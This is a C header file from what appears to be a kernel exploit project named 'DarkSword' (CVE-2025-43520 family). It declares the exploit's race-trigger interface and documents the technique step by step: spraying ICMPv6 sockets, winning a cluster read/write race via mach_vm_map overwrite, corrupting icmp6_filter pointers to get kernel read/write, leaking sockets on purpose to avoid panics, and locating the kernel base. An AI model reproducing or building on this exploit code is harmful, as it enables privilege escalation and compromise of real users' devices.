//
//  ds_race.h — the DarkSword kernel exploit trigger (CVE-2025-43520 family).
//

#ifndef DS_RACE_H
#define DS_RACE_H

#include "ds_common.h"
#include "ds_offsets.h"

/// Run the exploit stage only: sprays ICMPv6 sockets, wins the
/// cluster_write_contig/cluster_read_contig race with mach_vm_map(VM_FLAGS_OVERWRITE),
/// corrupts the icmp6_filter pointer pair, and returns with ds_krw live.
///
/// Blocking, thread-safe against concurrent runs via caller. On success:
///   * ds_krw.control_socket / ds_krw.rw_socket are live fds (leaked on purpose —
///     the refcounts were bumped so tearing them down cannot panic),
///   * g_engine_offsets was set from the branch table,
///   * *out_kernel_base is the located kernel Mach-O base.
///
/// Returns 0 on success; a nonzero mach error otherwise. Every loop is bounded —
/// a failure returns, it never hangs (fork rounds 35–37 lessons).
int ds_race_start(const ds_branch *branch, uint64_t *out_kernel_base);

/// The engine offsets the race used (branch table + chosen branch).
extern ds_engine_offsets g_engine_offsets;

/// The control socket's inpcb address (known-good kernel object recovered by the
/// race — the anchor for the self-chain). 0 before a successful race.
uint64_t ds_race_control_socket_pcb(void);

/// Free-thread control shared between the race worker and the caller.
typedef struct ds_race_shared {
    _Atomic uint64_t free_thread_start;
    _Atomic uint64_t free_target_sync;
    _Atomic uint64_t free_target_size_sync;
    _Atomic uint64_t target_object_sync;
    _Atomic uint64_t target_object_offset_sync;
    _Atomic uint64_t go_sync;
    _Atomic uint64_t race_sync;
    _Atomic uint64_t abort_race;
} ds_race_shared_t;

#endif /* DS_RACE_H */
